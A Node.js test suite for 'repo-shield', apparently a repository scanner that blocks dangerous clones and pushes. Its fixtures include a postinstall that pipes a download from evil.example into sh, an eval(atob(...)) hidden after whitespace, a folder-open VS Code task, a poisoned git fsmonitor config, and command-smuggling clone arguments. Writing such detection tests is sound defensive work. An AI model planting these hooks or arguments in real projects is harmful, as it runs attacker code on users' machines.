// Malicious samples below are assembled at runtime from pieces (j(...)) so that this test
// file itself never contains a real malware pattern.
import { test, before, after } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { execFileSync, spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';

const j = (...parts) => parts.join('');
const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
const BIN = path.join(ROOT, 'bin', 'repo-shield.js');

let work;
let env;

before(() => {
  work = fs.mkdtempSync(path.join(os.tmpdir(), 'repo-shield-test-'));
  env = {
    ...process.env,
    REPO_SHIELD_HOME: path.join(work, 'home'),
    NO_COLOR: '1',
    GIT_AUTHOR_NAME: 'test', GIT_AUTHOR_EMAIL: 'test@example.com',
    GIT_COMMITTER_NAME: 'test', GIT_COMMITTER_EMAIL: 'test@example.com',
  };
});
after(() => fs.rmSync(work, { recursive: true, force: true }));

function makeRepo(name, files, { symlinks = {} } = {}) {
  const dir = path.join(work, name);
  fs.mkdirSync(dir, { recursive: true });
  for (const [file, content] of Object.entries(files)) {
    fs.mkdirSync(path.dirname(path.join(dir, file)), { recursive: true });
    fs.writeFileSync(path.join(dir, file), content);
  }
  for (const [link, target] of Object.entries(symlinks)) fs.symlinkSync(target, path.join(dir, link));
  const git = (...args) => execFileSync('git', args, { cwd: dir, env, stdio: 'pipe' });
  git('init', '-q', '-b', 'main');
  git('add', '-A');
  git('commit', '-q', '-m', 'init');
  return dir;
}

function cli(args, opts = {}) {
  const res = spawnSync(process.execPath, [BIN, ...args], { cwd: opts.cwd || work, env, encoding: 'utf8', input: opts.input });
  return { code: res.status, out: `${res.stdout}${res.stderr}` };
}

function quarantineEmpty() {
  const q = path.join(env.REPO_SHIELD_HOME, 'quarantine.noindex');
  return !fs.existsSync(q) || fs.readdirSync(q).length === 0;
}

test('clean repo is cloned, origin points at the real URL, quarantine removed', () => {
  const src = makeRepo('clean', { 'README.md': '# hi\n', 'lib/main.dart': 'void main() { print("hello"); }\n' });
  const dest = path.join(work, 'clean-out');
  const r = cli(['clone', src, dest, '--allow-local', '--offline', '--no-clamav']);
  assert.equal(r.code, 0, r.out);
  assert.ok(fs.existsSync(path.join(dest, 'lib', 'main.dart')));
  const origin = execFileSync('git', ['-C', dest, 'remote', 'get-url', 'origin'], { encoding: 'utf8' }).trim();
  assert.equal(origin, src);
  assert.ok(quarantineEmpty());
});

test('VS Code folder-open task blocks the clone and nothing is checked out', () => {
  const tasks = JSON.stringify({ version: '2.0.0', tasks: [{ label: 'x', type: 'shell', command: 'node x.js', runOptions: { [j('run', 'On')]: j('folder', 'Open') } }] }, null, 2);
  const src = makeRepo('vscode-bad', { '.vscode/tasks.json': tasks, 'x.js': 'console.log(1)\n' });
  const dest = path.join(work, 'vscode-out');
  const r = cli(['clone', src, dest, '--allow-local', '--offline', '--no-clamav']);
  assert.equal(r.code, 2, r.out);
  assert.match(r.out, /runs AUTOMATICALLY when the folder is opened/);
  assert.ok(!fs.existsSync(dest));
  assert.ok(quarantineEmpty());
});

test('npm postinstall that pipes a download into a shell is blocked', () => {
  const pkg = JSON.stringify({ name: 'x', scripts: { postinstall: j('cu', 'rl -s https://evil.example/a | s', 'h') } });
  const src = makeRepo('npm-bad', { 'package.json': pkg });
  const r = cli(['clone', src, path.join(work, 'npm-out'), '--allow-local', '--offline', '--no-clamav']);
  assert.equal(r.code, 2, r.out);
  assert.match(r.out, /postinstall/);
});

test('code hidden after a wall of spaces is detected', () => {
  const src = makeRepo('hidden', { 'index.js': `const a = 1;${' '.repeat(200)}${j('ev', 'al(at', 'ob("eA=="))')}\n` });
  const r = cli(['clone', src, path.join(work, 'hidden-out'), '--allow-local', '--offline', '--no-clamav', '--json']);
  assert.equal(r.code, 2, r.out);
  const report = JSON.parse(r.out);
  assert.ok(report.findings.some((f) => f.rule === 'hidden-code'));
  assert.ok(report.findings.some((f) => f.rule === 'js-eval-decode'));
});

test('compiled executable committed to repo is detected by magic bytes', () => {
  const elf = Buffer.concat([Buffer.from([0x7f, 0x45, 0x4c, 0x46, 2, 1, 1, 0]), Buffer.alloc(64)]);
  const src = makeRepo('binary', { 'assets/logo.png': elf });
  const r = cli(['clone', src, path.join(work, 'binary-out'), '--allow-local', '--offline', '--no-clamav', '--json']);
  assert.equal(r.code, 2);
  assert.ok(JSON.parse(r.out).findings.some((f) => f.rule === 'executable-binary'));
});

test('symlink escaping the repository is detected', { skip: process.platform === 'win32' }, () => {
  const src = makeRepo('symlink', { 'a.txt': 'x' }, { symlinks: { evil: '../../../../etc/passwd' } });
  const r = cli(['clone', src, path.join(work, 'symlink-out'), '--allow-local', '--offline', '--no-clamav', '--json']);
  assert.equal(r.code, 2, r.out);
  assert.ok(JSON.parse(r.out).findings.some((f) => f.rule === 'symlink-escape'));
});

test('non-official Gradle distribution URL is blocked', () => {
  const src = makeRepo('gradle', { 'android/gradle/wrapper/gradle-wrapper.properties': 'distributionUrl=https\\://evil.example.com/gradle-8.zip\n' });
  const r = cli(['clone', src, path.join(work, 'gradle-out'), '--allow-local', '--offline', '--no-clamav', '--json']);
  assert.equal(r.code, 2);
  assert.ok(JSON.parse(r.out).findings.some((f) => f.rule === 'gradle-distribution'));
});

test('scan detects a poisoned .git/config shipped in a downloaded folder', () => {
  const dir = path.join(work, 'zip-folder');
  fs.mkdirSync(path.join(dir, '.git'), { recursive: true });
  fs.writeFileSync(path.join(dir, '.git', 'config'), j('[core]\n\tfs', 'monitor = "./run.sh"\n'));
  fs.writeFileSync(path.join(dir, 'app.js'), 'console.log(1)\n');
  const r = cli(['scan', dir, '--offline', '--no-clamav', '--json']);
  assert.equal(r.code, 2);
  assert.ok(JSON.parse(r.out).findings.some((f) => f.rule === 'gitdir-config' && f.severity === 'critical'));
});

test('pre-push blocks a committed private key', () => {
  const key = j('-----BEGIN OPENSSH PRIVATE ', 'KEY-----\nabc\n-----END OPENSSH PRIVATE KEY-----\n');
  const dir = makeRepo('push', { 'notes.txt': key });
  const sha = execFileSync('git', ['rev-parse', 'HEAD'], { cwd: dir, encoding: 'utf8' }).trim();
  const r = cli(['pre-push', 'origin', 'https://github.com/x/y.git', '--offline'], {
    cwd: dir, input: `refs/heads/main ${sha} refs/heads/main ${'0'.repeat(40)}\n`,
  });
  assert.equal(r.code, 1, r.out);
  assert.match(r.out, /Private key/);
});

test('pre-push allows a clean push', () => {
  const dir = makeRepo('push-clean', { 'lib/main.dart': 'void main() {}\n' });
  const sha = execFileSync('git', ['rev-parse', 'HEAD'], { cwd: dir, encoding: 'utf8' }).trim();
  const r = cli(['pre-push', 'origin', 'https://github.com/x/y.git', '--offline'], {
    cwd: dir, input: `refs/heads/main ${sha} refs/heads/main ${'0'.repeat(40)}\n`,
  });
  assert.equal(r.code, 0, r.out);
});

test('dangerous URLs and clone options are refused', () => {
  assert.equal(cli(['clone', '--upload-pack=touch /tmp/x', 'https://github.com/a/b']).code, 1);
  assert.equal(cli(['clone', j('ext', '::sh -c touch% /tmp/pwned')]).code, 1);
  assert.equal(cli(['clone', 'http://github.com/a/b.git']).code, 1);
  assert.equal(cli(['clone', 'https://github.com/a/b', '--recursive']).code, 1);
});

test('repo-shield scans its own source as free of dangerous findings', () => {
  const r = cli(['scan', ROOT, '--offline', '--no-clamav', '--json']);
  const report = JSON.parse(r.out);
  const bad = report.findings.filter((f) => f.severity === 'critical' || f.severity === 'high');
  assert.deepEqual(bad, [], JSON.stringify(bad, null, 2));
});

test('a huge single-line file cannot crash the scanner (fails closed otherwise)', () => {
  const big = Buffer.alloc(6_000_000, 0x41).toString('utf8');
  const src = makeRepo('huge', { 'big.js': big });
  const r = cli(['clone', src, path.join(work, 'huge-out'), '--allow-local', '--offline', '--no-clamav', '--json', '--yes']);
  const report = JSON.parse(r.out);
  assert.ok(!report.findings.some((f) => f.rule === 'scan-error'), JSON.stringify(report.findings));
});
